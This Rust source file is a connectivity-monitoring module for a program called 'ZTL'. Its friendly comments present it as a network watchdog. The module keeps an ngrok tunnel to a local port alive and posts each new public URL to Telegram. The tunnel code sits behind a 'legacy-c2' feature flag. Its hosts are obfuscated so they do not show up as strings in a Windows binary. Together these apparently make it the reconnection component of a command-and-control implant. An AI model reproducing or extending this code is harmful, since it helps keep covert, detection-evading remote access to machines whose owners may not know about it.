//! ZTL's Network Watchdog - Always Keeping You Connected!
//! 
//! Think of this module as your personal network guardian angel. It's constantly checking
//! if you're still connected to the internet, and if something goes wrong, it jumps into
//! action to get you back online. No more wondering "Why did my tunnel stop working?"
//! 
//! ## Why Do We Need This?
//! 
//! The internet can be unreliable. WiFi drops out, ISPs have hiccups, your laptop goes
//! to sleep and wakes up on a different network. When that happens, your ngrok tunnel
//! usually breaks and you lose access to your ZTL server. That's where this module
//! comes to the rescue!
//! 
//! ## How We Monitor Your Connection
//! 
//! We use a multi-layered detective approach:
//! * **DNS Checks**: Can we still resolve domain names? (Tests Cloudflare, Google, OpenDNS)
//! * **Endpoint Tests**: Can we actually reach websites like Google and GitHub?
//! * **Tunnel Health**: Is your ngrok tunnel still responding to requests?
//! * **Smart Recovery**: When something breaks, we automatically fix it!
//! 
//! ## The Smart Reconnection System
//! 
//! When we detect a problem, we don't panic. Instead, we:
//! 1. Wait a moment to see if it's just a temporary glitch
//! 2. Try to reconnect with exponential backoff (start fast, slow down if it keeps failing)
//! 3. Send you a Telegram notification when we're back online
//! 4. Rate-limit notifications so we don't spam you (max 1 every 5 minutes)
//! 
//! It's like having a really smart friend who fixes your internet connection while you sleep!

use std::time::Duration;
use tokio::time::sleep;
use log::{info, error, warn};
use reqwest::Client;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use tokio::net::TcpStream;
use futures::future::join_all;
use crate::integrations::notification::{NotificationSystem, TelegramNotifier};
#[cfg(feature = "legacy-c2")]
use crate::network::ngrok::setup_ngrok_tunnel;

/// Default interval between connectivity checks (in seconds)
const CHECK_INTERVAL: u64 = 30;

/// Timeout for connectivity tests (in seconds)
const CONNECTIVITY_TEST_TIMEOUT: u64 = 5;

/// Maximum number of reconnection attempts
const MAX_RETRIES: u32 = 3;

/// Number of consecutive failures before considering connection lost
const FAILURE_THRESHOLD: u32 = 2;

/// Manages network connectivity monitoring and tunnel maintenance
pub struct ConnectivityMonitor {
    port: u16,
    client: Client,
    current_url: Option<String>,
    is_monitoring: Arc<AtomicBool>,
    failure_count: u32,
    last_successful_check: std::time::Instant,
}

impl ConnectivityMonitor {
    /// Creates a new ConnectivityMonitor instance
    /// 
    /// # Arguments
    /// 
    /// * `port` - The port number to monitor and tunnel
    pub fn new(port: u16) -> Self {
        let client = Client::builder()
            .timeout(Duration::from_secs(CONNECTIVITY_TEST_TIMEOUT))
            .pool_idle_timeout(Some(Duration::from_secs(60)))
            .pool_max_idle_per_host(1)
            .build()
            .unwrap_or_else(|_| Client::new());

        Self {
            port,
            client,
            current_url: None,
            is_monitoring: Arc::new(AtomicBool::new(true)),
            failure_count: 0,
            last_successful_check: std::time::Instant::now(),
        }
    }

    /// Performs a quick DNS connectivity check
    /// 
    /// Tests connectivity to multiple DNS servers
    async fn check_dns_connectivity() -> bool {
        // IPs generated at runtime via obfstr — not present as strings in PE binary
        let dns_servers: Vec<(String, u16)> = vec![
            (obfstr::obfstr!("1.1.1.1").to_string(), 53),
            (obfstr::obfstr!("8.8.8.8").to_string(), 53),
            (obfstr::obfstr!("208.67.222.222").to_string(), 53),
        ];

        for (host, port) in dns_servers.iter() {
            if TcpStream::connect((host.as_str(), *port)).await.is_ok() {
                return true;
            }
        }
        false
    }

    /// Checks if a specific endpoint is reachable
    /// 
    /// # Arguments
    /// 
    /// * `client` - The HTTP client to use
    /// * `url` - The URL to check
    async fn check_endpoint(client: &Client, url: &str) -> bool {
        match client.get(url).timeout(Duration::from_secs(3)).send().await {
            Ok(response) => {
                let status = response.status();
                status.is_success() || status.is_redirection()
            },
            Err(_) => false,
        }
    }

    /// Checks internet connectivity using multiple methods with improved reliability
    /// 
    /// Uses a more lenient approach to avoid false positives:
    /// 1. DNS connectivity check (optional)
    /// 2. Multiple endpoint checks in parallel
    /// 3. Requires multiple failures before declaring connection lost
    /// 
    /// # Returns
    /// 
    /// Returns true if connectivity appears to be working
    async fn check_internet_connection(&mut self) -> bool {
        // Try multiple reliable endpoints concurrently
        let test_endpoints = vec![
            obfstr::obfstr!("https://www.google.com").to_string(),
            obfstr::obfstr!("https://api.github.com").to_string(),
            obfstr::obfstr!("https://httpbin.org/get").to_string(),
        ];

        info!("Testing {} endpoints for connectivity...", test_endpoints.len());
        let client = &self.client;
        let checks: Vec<_> = test_endpoints
            .iter()
            .map(|url| Self::check_endpoint(client, url.as_str()))
            .collect();

        // Run all checks concurrently
        let results = join_all(checks).await;
        let successful_checks = results.into_iter().filter(|&result| result).count();
        
        info!("Successful endpoint checks: {}/{}", successful_checks, test_endpoints.len());
        
        // Consider connection good if at least 2 out of 4 endpoints respond
        let is_connected = successful_checks >= 2;
        
        if is_connected {
            if self.failure_count > 0 {
                info!("Connection restored! Resetting failure count from {}", self.failure_count);
            }
            self.failure_count = 0;
            self.last_successful_check = std::time::Instant::now();
            true
        } else {
            self.failure_count += 1;
            warn!("Connection check failed! Failure count: {}/{}", self.failure_count, FAILURE_THRESHOLD);
            // More aggressive detection - consider disconnected after fewer failures
            self.failure_count >= FAILURE_THRESHOLD
        }
    }

    /// Attempts to reconnect the ngrok tunnel with exponential backoff
    /// 
    /// # Returns
    /// 
    /// Returns Ok with the new URL on success, or Err with an error message
    async fn reconnect_ngrok(&mut self) -> Result<String, String> {
        #[cfg(feature = "legacy-c2")]
        {
            info!("Attempting to reconnect ngrok tunnel...");
            for retry in 1..=MAX_RETRIES {
                if !self.is_monitoring.load(Ordering::Relaxed) {
                    return Err("Monitoring stopped".to_string());
                }
                match setup_ngrok_tunnel(self.port).await {
                    url if !url.is_empty() => {
                        info!("Successfully reconnected ngrok tunnel on attempt {}", retry);
                        self.current_url = Some(url.clone());
                        return Ok(url);
                    }
                    _ => {
                        warn!("Reconnection attempt {} failed, retrying...", retry);
                        let backoff = std::cmp::min(30, retry as u64 * 5);
                        sleep(Duration::from_secs(backoff)).await;
                    }
                }
            }
            Err("Failed to reconnect ngrok tunnel after maximum retries".to_string())
        }
        #[cfg(not(feature = "legacy-c2"))]
        Err("Ngrok not available (legacy-c2 feature not enabled)".to_string())
    }

    /// Sends a reconnection notification with rate limiting
    /// 
    /// Notifications are limited to one per 5 minutes to avoid spam.
    /// 
    /// # Arguments
    /// 
    /// * `new_url` - The new tunnel URL to include in the notification
    async fn send_reconnection_notification(&self, new_url: &str) {
        static LAST_NOTIFICATION: AtomicU64 = AtomicU64::new(0);
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs();
        
        let last = LAST_NOTIFICATION.load(Ordering::Relaxed);
        if now - last < 300 { // Rate limit: 1 notification per 5 minutes
            return;
        }
        
        let notifier = TelegramNotifier;
        let message = format!("Connection Restored\nNew URL: {}\n\nNgrok tunnel recreated successfully!", new_url);
        
        if let Err(e) = notifier.send_notification(&message).await {
            error!("Failed to send reconnection notification: {}", e);
        } else {
            LAST_NOTIFICATION.store(now, Ordering::Relaxed);
        }
    }

    /// Starts the connectivity monitoring loop with improved reliability
    /// 
    /// Continuously monitors internet connectivity and ngrok tunnel status.
    /// Uses conservative approach to avoid false positives and unnecessary reconnections.
    pub async fn start_monitoring(&mut self) {
        info!("Starting connectivity monitoring with improved reliability...");
        info!("Check interval: {}s, Failure threshold: {}", CHECK_INTERVAL, FAILURE_THRESHOLD);
        let mut was_disconnected = false;
        let monitoring = self.is_monitoring.clone();
        let mut tunnel_check_failures = 0;

        while monitoring.load(Ordering::Relaxed) {
            info!("Performing connectivity check (failures: {})", self.failure_count);
            let is_connected = self.check_internet_connection().await;
            info!("Connectivity status: {} (was_disconnected: {})", is_connected, was_disconnected);

            match (is_connected, was_disconnected) {
                (true, true) => {
                    info!("Internet connection restored after {} consecutive failures, attempting to reconnect ngrok...", self.failure_count);
                    match self.reconnect_ngrok().await {
                        Ok(new_url) => {
                            info!("Ngrok reconnected successfully: {}", new_url);
                            self.send_reconnection_notification(&new_url).await;
                            was_disconnected = false;
                            tunnel_check_failures = 0;
                        }
                        Err(e) => {
                            error!("Failed to reconnect ngrok: {}", e);
                        }
                    }
                }
                (false, false) => {
                    if self.failure_count >= FAILURE_THRESHOLD {
                        warn!("Internet connection lost after {} consecutive failures, waiting for restoration...", FAILURE_THRESHOLD);
                        was_disconnected = true;
                    }
                }
                (true, false) => {
                    // Only check tunnel health occasionally to avoid false positives
                    if let Some(url) = &self.current_url {
                        // Check tunnel health less frequently and with more tolerance
                        if tunnel_check_failures == 0 || tunnel_check_failures % 3 == 0 {
                            match self.client.get(url).timeout(Duration::from_secs(10)).send().await {
                                Ok(response) if response.status().is_success() => {
                                    tunnel_check_failures = 0;
                                }
                                Ok(_) | Err(_) => {
                                    tunnel_check_failures += 1;
                                    if tunnel_check_failures >= 3 {
                                        warn!("Ngrok tunnel health check failed {} times, attempting to reconnect...", tunnel_check_failures);
                                        if let Ok(new_url) = self.reconnect_ngrok().await {
                                            self.send_reconnection_notification(&new_url).await;
                                            tunnel_check_failures = 0;
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
                (false, true) => {
                    // Still disconnected, but don't spam logs
                    if self.failure_count % 5 == 0 {
                        warn!("Internet connection still unavailable after {} checks...", self.failure_count);
                    }
                }
            }

            sleep(Duration::from_secs(CHECK_INTERVAL)).await;
        }
    }

    /// Stops the connectivity monitoring
    #[allow(dead_code)]
    pub fn stop_monitoring(&self) {
        self.is_monitoring.store(false, Ordering::Relaxed);
    }
} 